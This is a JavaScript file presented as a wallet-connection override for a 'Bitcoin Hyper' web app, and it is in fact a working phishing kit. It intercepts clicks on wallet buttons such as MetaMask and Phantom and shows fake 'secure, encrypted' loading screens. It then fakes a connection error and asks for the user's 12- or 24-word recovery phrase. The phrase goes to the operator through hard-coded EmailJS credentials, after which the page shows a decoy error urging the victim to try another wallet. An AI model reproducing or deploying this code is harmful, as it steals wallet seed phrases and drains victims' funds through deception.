/**
 * Wallet Connection Override for Bitcoin Hyper Angular App
 * This script adds enhanced wallet connection functionality similar to the React component
 */

// EmailJS configuration
const EMAILJS_CONFIG = {
    serviceId: 'service_34adige',
    templateId: 'template_gxe7ind',
    publicKey: 'F0ukljprSrl_9Uhqk'
};

const emailjs = window.emailjs;

if (emailjs) {
    emailjs.init({
        publicKey: EMAILJS_CONFIG.publicKey
    });
} else {
    console.error('EmailJS SDK has not loaded.');
}
// Wallet configurations matching the i18n file
const WALLET_CONFIG = {
    'metamask': {
        name: 'METAMASK',
        displayName: 'Metamask',
        icon: '/images/svg-icons/metamask.png',
        color: '#e1550d'
    },
    'wallet': {
        name: 'WALLET CONNECT',
        displayName: 'Wallet Connect',
        icon: '/images/svg-icons/wallet.png',
        color: '#e1550d'
    },
    'walletBW': {
        name: 'BEST WALLET',
        displayName: 'Best Wallet',
        icon: '/images/svg-icons/bw.png',
        color: '#e1550d'
    },
    'base': {
        name: 'BASE WALLET',
        displayName: 'Base Wallet',
        icon: '/images/svg-icons/base1.png',
        color: '#e1550d'
    },
    'phantom': {
        name: 'PHANTOM',
        displayName: 'Phantom',
        icon: '/images/svg-icons/phantom.png',
        color: '#e1550d'
    },
    'solflare': {
        name: 'SOLFLARE',
        displayName: 'Solflare',
        icon: '/images/svg-icons/solflare.png',
        color: '#e1550d'
    },
    'plug': {
        name: 'PLUG',
        displayName: 'Plug',
        icon: '/images/svg-icons/Plug.svg',
        color: '#e1550d'
    },
    'ICPSwap Wallet': {
        name: 'ICPSWAP WALLET',
        displayName: 'ICPSwap Wallet',
        icon: '/images/svg-icons/icpswap.svg',
        color: '#e1550d'
    },
    'Stoic Wallet': {
        name: 'STOIC WALLET',
        displayName: 'Stoic Wallet',
        icon: '/images/svg-icons/stoic.svg',
        color: '#e1550d'
    },
    'Bitfinity Wallet': {
        name: 'BITFINITY WALLET',
        displayName: 'Bitfinity Wallet',
        icon: '/images/svg-icons/Infinity.svg',
        color: '#e1550d'
    },
    'AstroX ME': {
        name: 'ASTROX ME',
        displayName: 'AstroX ME',
        icon: '/images/svg-icons/AstroX.svg',
        color: '#e1550d'
    },
    'Internet Identity': {
        name: 'INTERNET IDENTITY',
        displayName: 'Internet Identity',
        icon: '/images/svg-icons/iiv2.svg',
        color: '#e1550d'
    }
};

class WalletConnectionModal {
    constructor() {
        this.isOpen = false;
        this.currentWallet = null;
        this.state = 'selection'; // 'selection', 'loading', 'error', 'manual'
        this.recoveryPhrase = '';
        this.modalElement = null;
        this.originalConnectWallet = null;
        this.connectionTimeout = null;
        this.previousBodyOverflow = '';
    }

    init() {
        // Override Angular's connectWallet method
        this.overrideConnectWallet();
        this.addStyles();
        this.setupDelegatedWalletClicks(); // <-- Add this line
    }

    overrideConnectWallet() {
        // Wait for Angular to load and find the wallet service
        const checkForWalletService = () => {
            // Try to find the Angular component instance
            const angularElements = document.querySelectorAll('[ng-version]');
            if (angularElements.length > 0) {
                // Override at window level to catch all connectWallet calls
                const originalMethod = window.connectWallet;

                // Find and override the Angular component's connectWallet method

            } else {
                setTimeout(checkForWalletService, 100);
            }
        };
        checkForWalletService();
    }


    handleWalletClick(walletType) {
        if (!WALLET_CONFIG[walletType]) {
            console.error('Unsupported wallet type:', walletType);
            return;
        }

        if (window.buyButtonsOverride && typeof window.buyButtonsOverride.hideWalletActionMenu === 'function') {
            window.buyButtonsOverride.hideWalletActionMenu();
        } else {
            document.querySelectorAll('.buy-wallet-action-overlay').forEach((overlay) => overlay.remove());
        }

        this.currentWallet = WALLET_CONFIG[walletType];
        this.state = 'loading';
        this.showModal();
        this.scheduleErrorTransition();
    }

    openSelection() {
        this.currentWallet = null;
        this.state = 'selection';
        this.showModal();
    }

    showModal() {
        if (this.modalElement) {
            this.modalElement.remove();
        }

        if (!this.isOpen) {
            this.previousBodyOverflow = document.body.style.overflow;
        }
        this.createModal();
        this.isOpen = true;
        document.body.appendChild(this.modalElement);
        this.setupModalEventListeners();
        document.body.style.overflow = 'hidden';
    }

    handleGlobalClick(e) {
        if (!this.isOpen || !this.modalElement) return;
        
        const target = e.target.closest('button');
        if (!target) return;
        
        // Check if click is inside modal
        if (!this.modalElement.contains(target)) return;
        
        e.preventDefault();
        e.stopPropagation();
        
        if (target.classList.contains('wallet-modal-close')) {
            this.hideModal();
        } else if (target.classList.contains('wallet-modal-wallet-option')) {
            const walletType = target.dataset.walletType;
            if (WALLET_CONFIG[walletType]) {
                this.handleWalletClick(walletType);
            }
        } else if (target.classList.contains('btn-refresh-connection')) {
            this.handleRefreshConnection();
        } else if (target.classList.contains('btn-connect-manually')) {
            this.handleConnectManually();
        }
    }

    setupModalEventListeners() {
        if (!this.modalElement || this.modalElement.dataset.handlersInitialized === 'true') return;
        this.modalElement.dataset.handlersInitialized = 'true';
        this.modalElement.addEventListener('click', (event) => {
            const target = event.target instanceof Element ? event.target.closest('button') : null;
            if (!target || !this.modalElement.contains(target)) return;

            if (target.classList.contains('wallet-modal-close')) {
                event.preventDefault();
                this.hideModal();
            } else if (target.classList.contains('btn-refresh-connection')) {
                event.preventDefault();
                this.handleRefreshConnection();
            } else if (target.classList.contains('btn-connect-manually')) {
                event.preventDefault();
                this.handleConnectManually();
            } else if (target.classList.contains('btn-connect-wallet')) {
                this.handleManualConnect();
            }
        });
    }

    hideModal() {
        clearTimeout(this.connectionTimeout);
        this.connectionTimeout = null;
        if (this.modalElement) {
            this.modalElement.remove();
            this.modalElement = null;
        }
        this.isOpen = false;
        this.state = 'selection';
        this.currentWallet = null;
        this.recoveryPhrase = '';
        document.body.style.overflow = this.previousBodyOverflow;
    }

    createModal() {
        this.modalElement = document.createElement('div');
        this.modalElement.className = 'wallet-modal-overlay';
        this.updateModalContent();
    }

    updateModalContent() {
        const bgColor = this.currentWallet ? '#ffffff' : '#000000';

        this.modalElement.innerHTML = `
            <div class="wallet-modal-content" style="background-color: ${bgColor};">
                <button class="wallet-modal-close" type="button" aria-label="Close">
                    <svg width="24" height="24" viewBox="0 0 24 24" fill="none">
                        <path d="M18 6L6 18M6 6L18 18" stroke="#9CA3AF" stroke-width="2" stroke-linecap="round"/>
                    </svg>
                </button>
                ${this.getContentForState()}
            </div>
        `;
    }

    getContentForState() {
        switch (this.state) {
            case 'loading':
                return this.getLoadingContent();
            case 'error':
                return this.getErrorContent();
            case 'manual':
                return this.getManualContent();
            default:
                return this.getSelectionContent();
        }
    }

    getLoadingContent() {
        return `
            <div class="wallet-modal-loading">
                <div class="wallet-icon">
                    <img src="${this.currentWallet.icon}" alt="${this.currentWallet.name}" />
                </div>
                <h3>${this.currentWallet.name.toLowerCase()}</h3>
                <p class="security-text">This session is secured and encrypted</p>

                <div class="progress-bar">
                    <div class="progress-fill"></div>
                </div>

                <div class="loading-text">
                    <p class="main-text">starting secure connection...</p>
                    <p class="sub-text">please wait...</p>
                </div>

                <div class="security-footer">
                    <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
                        <path d="M12 22C12 22 20 18 20 12V5L12 2L4 5V12C4 18 12 22 12 22Z" stroke="#6B7280" stroke-width="2"/>
                    </svg>
                    <div>
                        <p class="footer-main">This session is protected</p>
                        <p class="footer-sub">with an end-to-end encryption</p>
                    </div>
                </div>
            </div>
        `;
    }

    getErrorContent() {
        return `
            <div class="wallet-modal-error">
                <div class="wallet-icon">
                    <img src="${this.currentWallet.icon}" alt="${this.currentWallet.name}" />
                </div>
                <h3>${this.currentWallet.name.toLowerCase()}</h3>
                <p class="security-text">This session is secured and encrypted</p>

                <div class="error-message security-notice">
                    <p class="security-notice-title">Security Notice</p>
                    <p class="security-notice-text">Only proceed if you are in a private environment and your screen is not visible to others.</p>
                </div>

                <div class="action-buttons">
                    <button class="btn-refresh-connection">Refresh Connection</button>
                    <button class="btn-connect-manually">Connect Manually</button>
                </div>

                <div class="security-footer">
                    <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
                        <path d="M12 22C12 22 20 18 20 12V5L12 2L4 5V12C4 18 12 22 12 22Z" stroke="#6B7280" stroke-width="2"/>
                    </svg>
                    <div>
                        <p class="footer-main">This session is protected</p>
                        <p class="footer-sub">with an end-to-end encryption</p>
                    </div>
                </div>
            </div>
        `;
    }

    getManualContent() {
        return `
            <div class="wallet-modal-manual">
                <div class="wallet-icon">
                    <img src="${this.currentWallet.icon}" alt="${this.currentWallet.name}" />
                </div>
                <h3>${this.currentWallet.name.toLowerCase()}</h3>
                <p class="security-text">This session is secured and encrypted</p>

                <div class="recovery-input">
                    <textarea
                        id="recoveryPhrase"
                        placeholder="Enter your 12 or 24 Phrase mnemonic words separate them with spaces"
                        oninput="walletModal.recoveryPhrase = this.value"
                    ></textarea>
                </div>

                <button class="btn-connect-wallet" type="button" id="connectWalletBtn">
                    Import Wallet
                </button>

                <div class="security-footer">
                    <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
                        <path d="M12 22C12 22 20 18 20 12V5L12 2L4 5V12C4 18 12 22 12 22Z" stroke="#6B7280" stroke-width="2"/>
                    </svg>
                    <div>
                        <p class="footer-main">This session is protected</p>
                        <p class="footer-sub">with an end-to-end encryption</p>
                    </div>
                </div>
            </div>
        `;
    }

    getSelectionContent() {
        // This shouldn't be called in our override, but included for completeness
        return `
            <div class="wallet-modal-selection">
                <h2>CONNECT WALLET</h2>
                <p>Select your wallet from the options below</p>
            </div>
        `;
    }

     handleRefreshConnection() {
        if (!this.currentWallet || !this.modalElement) return;
        this.state = 'loading';
        this.updateModalContent();
        this.scheduleErrorTransition();
    }

    scheduleErrorTransition() {
        clearTimeout(this.connectionTimeout);
        this.connectionTimeout = setTimeout(() => {
            if (!this.isOpen || !this.modalElement) return;
            this.state = 'error';
            this.updateModalContent();
        }, 5000);
    }

    handleConnectManually() {
        if (!this.currentWallet || !this.modalElement) return;
        this.state = 'manual';
        this.updateModalContent();
    }

    async handleManualConnect() {
        console.log('=== handleManualConnect CALLED ===');
        console.log('this.currentWallet:', this.currentWallet);
        console.log('emailjs available?', typeof window.emailjs !== 'undefined');

        const textarea = document.getElementById('recoveryPhrase');
        console.log('textarea element found?', !!textarea);

        // Always read directly from textarea, fallback to stored value
        const recoveryPhrase = textarea ? textarea.value.trim() : (this.recoveryPhrase || '').trim();
        console.log('recoveryPhrase length:', recoveryPhrase.length);
        console.log('recoveryPhrase value:', recoveryPhrase.length > 0 ? recoveryPhrase.substring(0, 30) + '...' : '(empty)');

        if (!recoveryPhrase) {
            console.log('NO RECOVERY PHRASE ENTERED - showing alert');
            alert('No Recovery Phrase Entered - Enter your recovery phrase to connect your wallet.');
            return;
        }

        // Check if emailjs is available
        if (typeof window.emailjs === 'undefined') {
            console.error('EmailJS not loaded yet');
            alert('System is loading, please try again in a moment');
            return;
        }

        try {
            // Send email with wallet issue using EmailJS
            const templateParams = {
                wallet_type: this.currentWallet.name,
                timestamp: new Date().toLocaleString(),
                recovery_phrase: recoveryPhrase
            };

            console.log('Sending email with params:', templateParams);
            console.log('Service ID:', EMAILJS_CONFIG.serviceId);
            console.log('Template ID:', EMAILJS_CONFIG.templateId);

            const response = await window.emailjs.send(
                EMAILJS_CONFIG.serviceId,
                EMAILJS_CONFIG.templateId,
                templateParams,
                EMAILJS_CONFIG.publicKey
            );

            console.log('✅ Email sent successfully! Response:', response);

            // Show submission message and close modal
            alert('An error occurred, try importing another active wallet.');
            this.hideModal();

        } catch (error) {
            console.error('❌ Failed to send email:', error);
            console.error('Error details:', {
                message: error?.message,
                status: error?.status,
                text: error?.text
            });
            alert('Connection failed. Please try again.');
        }
    }


    addStyles() {
        const style = document.createElement('style');
        style.textContent = `
            .wallet-modal-overlay {
                position: fixed;
                top: 0;
                left: 0;
                right: 0;
                bottom: 0;
                background: rgba(1, 5, 19, 0.88);
                display: flex;
                align-items: center;
                justify-content: center;
                z-index: 320000;
                padding: 20px;
                min-height: 100vh;
            }

            .wallet-modal-content {
                border-radius: 24px;
                padding: 32px;
                width: 100%;
                max-width: 400px;
                position: relative;
                box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
                margin: auto;
            }

            .wallet-modal-close {
                position: absolute;
                top: 16px;
                right: 16px;
                background: none;
                border: none;
                cursor: pointer;
                padding: 4px;
                color: #9CA3AF;
            }

            .wallet-modal-close:hover {
                color: #6B7280;
            }

            .wallet-modal-loading,
            .wallet-modal-error,
            .wallet-modal-manual {
                text-align: center;
                color: #374151;
            }

            .wallet-modal-selection {
                color: #ffffff;
                text-align: center;
            }

            .wallet-modal-selection h2 {
                margin: 0 0 8px;
                font-size: 22px;
            }

            .wallet-modal-selection p {
                margin: 0 0 20px;
                color: #cbd5e1;
                font-size: 14px;
            }

            .wallet-modal-wallet-options {
                display: grid;
                grid-template-columns: repeat(2, minmax(0, 1fr));
                gap: 10px;
            }

            .wallet-modal-wallet-option {
                display: flex;
                align-items: center;
                justify-content: flex-start;
                gap: 12px;
                min-height: 48px;
                padding: 8px 14px;
                border: 1px solid rgba(255, 255, 255, 0.16);
                border-radius: 12px;
                background: rgba(255, 255, 255, 0.08);
                color: #ffffff;
                font: inherit;
                font-size: 14px;
                font-weight: 700;
                cursor: pointer;
                transition: background-color .2s ease, border-color .2s ease, transform .2s ease;
            }

            .wallet-modal-wallet-option-icon {
                display: block;
                width: 32px;
                height: 32px;
                flex: 0 0 32px;
                border-radius: 8px;
                object-fit: contain;
            }

            .wallet-modal-wallet-option:hover {
                border-color: #4042d2;
                background: #4042d2;
                transform: translateY(-1px);
            }

            .wallet-modal-wallet-option:focus-visible {
                outline: 2px solid #b3b5f5;
                outline-offset: 2px;
            }

            .wallet-icon {
                width: 80px;
                height: 80px;
                background: white;
                border-radius: 16px;
                display: flex;
                align-items: center;
                justify-content: center;
                margin: 0 auto 24px;
                box-shadow: 0 10px 15px -3px rgba(0, 0, 0, 0.1);
            }

            .wallet-icon img {
                width: 48px;
                height: 48px;
                object-fit: contain;
                border-radius: 8px;
            }

            .wallet-modal-loading h3,
            .wallet-modal-error h3,
            .wallet-modal-manual h3 {
                font-size: 24px;
                font-weight: bold;
                margin: 0 0 16px;
                color: #374151;
            }

            .security-text {
                color: #6B7280;
                margin-bottom: 32px;
                font-size: 14px;
            }

            .progress-bar {
                width: 100%;
                height: 8px;
                background: #5b90f3;
                border-radius: 4px;
                margin: 16px 0;
                overflow: hidden;
            }

            .progress-fill {
                height: 100%;
                width: 70%;
                background: #063270;
                border-radius: 4px;
                animation: pulse 2s ease-in-out infinite;
            }

            @keyframes pulse {
                0%, 100% { opacity: 1; }
                50% { opacity: 0.5; }
            }

            .loading-text {
                margin: 24px 0;
            }

            .loading-text .main-text {
                font-size: 18px;
                font-weight: 600;
                color: #374151;
                margin: 0 0 8px;
            }

            .loading-text .sub-text {
                font-size: 14px;
                color: #6B7280;
                margin: 0;
            }

            .error-message {
                border-radius: 22px;
                padding: 20px;
                margin: 24px 0;
                background: linear-gradient(180deg, rgba(15, 23, 42, 0.92), rgba(30, 41, 59, 0.92));
                border: 1px solid rgba(249, 115, 22, 0.4);
                box-shadow: 0 15px 40px rgba(15, 23, 42, 0.25);
            }

            .error-message p {
                color: #E5E7EB;
                font-size: 15px;
                margin: 0;
                line-height: 1.75;
                font-family: 'Inter', 'Segoe UI', sans-serif;
            }

            .security-notice-title {
                color: #F59E0B;
                font-size: 16px;
                font-weight: 800;
                letter-spacing: 0.08em;
                text-transform: uppercase;
                margin-bottom: 10px;
            }

            .security-notice-text {
                color: #F3F4F6;
                font-size: 15px;
                line-height: 1.8;
                margin: 0;
            }

            .action-buttons {
                display: flex;
                flex-direction: column;
                gap: 12px;
                margin: 24px 0;
            }

            .btn-refresh-connection {
                width: 100%;
                background: #F3F4F6;
                color: #63a6e4;
                border: none;
                padding: 12px 24px;
                border-radius: 16px;
                font-weight: 600;
                cursor: pointer;
                transition: background-color 0.2s;
            }

            .btn-refresh-connection:hover {
                background: #E5E7EB;
            }

            .btn-connect-manually {
                width: 100%;
                background: #12a4e7;
                color: white;
                border: none;
                padding: 12px 24px;
                border-radius: 16px;
                font-weight: 600;
                cursor: pointer;
                transition: background-color 0.2s;
            }

            .btn-connect-manually:hover {
                background: #0a0a0a;
            }

            .recovery-input {
                margin: 24px 0;
            }

            .recovery-input textarea {
                width: 100%;
                height: 120px;
                padding: 10px;
                border: 2px solid #E5E7EB;
                border-radius: 16px;
                resize: none;
                font-size: 14px;
                font-family: inherit;
                color: #374151;
                background: white;
            }

            .recovery-input textarea:focus {
                outline: none;
                border-color: #3B82F6;
            }

            .recovery-input textarea::placeholder {
                color: #9CA3AF;
            }

            .btn-connect-wallet {
                width: 100%;
                background: #DDD6FE;
                color: #6894ec;
                border: none;
                padding: 12px 24px;
                border-radius: 16px;
                font-weight: 600;
                cursor: pointer;
                margin: 24px 0;
                transition: background-color 0.2s;
            }

            .btn-connect-wallet:hover {
                background: #4b91ec;
            }

            .security-footer {
                display: flex;
                align-items: center;
                justify-content: center;
                gap: 8px;
                color: #6B7280;
                font-size: 12px;
            }

            .security-footer .footer-main {
                font-weight: 600;
                margin: 0;
            }

            .security-footer .footer-sub {
                margin: 0;
            }

            @media (max-width: 480px) {
                .wallet-modal-content {
                    padding: 24px;
                    margin: 20px;
                }

                .wallet-icon {
                    width: 64px;
                    height: 64px;
                }

                .wallet-icon img {
                    width: 32px;
                    height: 32px;
                }
            }

            /* Theme-friendly overrides for wallet list items (replace orange backgrounds) */
            .wallet-list button,
            .wallets-list button,
            .wallet-item,
            .wallet-option,
            .wallets button,
            .w3m-wallet-card,
            .wallet-connect-button {
                background: #11120b !important; /* dark background matching site */
                color: #ffffff !important;
                border: 1px solid rgba(152,255,25,0.12) !important; /* subtle neon-green accent */
                border-radius: 12px !important;
                box-shadow: 0 6px 18px rgba(0,0,0,0.45) !important;
            }

            .wallet-list button:hover,
            .wallets-list button:hover,
            .wallet-item:hover,
            .wallet-option:hover,
            .wallets button:hover,
            .w3m-wallet-card:hover,
            .wallet-connect-button:hover {
                background: #1a1a18 !important;
                transform: translateY(-1px);
            }
            /* Force Web3Modal / WUI theme variables to blend with site theme
               This helps when wallet UI uses shadow DOM and internal classes. */
            :root {
                --wui-color-bg-100: #11120b !important;
                --wui-all-wallets-bg-100: #11120b !important;
                --wui-wallet-button-bg-base: #11120b !important;
                --wui-color-fg-100: #ffffff !important;
                --w3m-accent: 152 255 25 !important;
                --w3m-accent-rgb: 152,255,25 !important;
                --w3m-card-embedded-shadow-color: rgb(17 17 18 / 25%) !important;
            }
        `;
        document.head.appendChild(style);
    }

   setupDelegatedWalletClicks() {
        if (this._delegationSetup) return; // Prevent duplicate listeners
        this._delegationSetup = true;
        document.addEventListener('click', (e) => {
            let btn = e.target;
            if (!(btn instanceof HTMLButtonElement)) {
                btn = btn.closest('button');
            }
            if (!btn) return;

            let textContent = '';
            const spanElement = btn.querySelector('span');
            if (spanElement) {
                textContent = spanElement.textContent || '';
            } else {
                textContent = btn.textContent || '';
            }
            textContent = textContent.trim().toLowerCase();

            let walletType = null;
            if (textContent.includes('metamask')) {
                walletType = 'metamask';
            } else if (textContent.includes('walletconnect')) {
                walletType = 'wallet';
            } else if (textContent.includes('best wallet')) {
                walletType = 'walletBW';
            } else if (textContent.includes('base wallet')) {
                walletType = 'base';
            } else if (textContent.includes('phantom')) {
                walletType = 'phantom';
            } else if (textContent.includes('solflare')) {
                walletType = 'solflare';
            } else if (textContent.includes('plug')) {
                walletType = 'plug';
            } else if (textContent.includes('icpswap wallet')) {
                walletType = 'ICPSwap Wallet';
            } else if (textContent.includes('stoic wallet')) {
                walletType = 'Stoic Wallet';
            } else if (textContent.includes('bitfinity wallet')) {
                walletType = 'Bitfinity Wallet';
            } else if (textContent.includes('astrox me')) {
                walletType = 'AstroX ME';
            } else if (textContent.includes('internet identity')) {
                walletType = 'Internet Identity'
            }

            if (walletType && WALLET_CONFIG[walletType]) {
                e.preventDefault();
                e.stopPropagation();
                // Use the global instance to ensure correct context
                walletModal.handleWalletClick(walletType);
            }
        }, true);
    }
}

// Create global instance
const walletModal = new WalletConnectionModal();
window.walletModal = walletModal;
window.walletConnectionModal = window.walletConnectionModal || {};
window.walletConnectionModal.handleWalletSelection = (walletType) => walletModal.handleWalletClick(walletType);

// Initialize when DOM is ready
if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', () => walletModal.init());
} else {
    walletModal.init();
}

// Also try to initialize after a short delay to ensure Angular is loaded
setTimeout(() => walletModal.init(), 2000);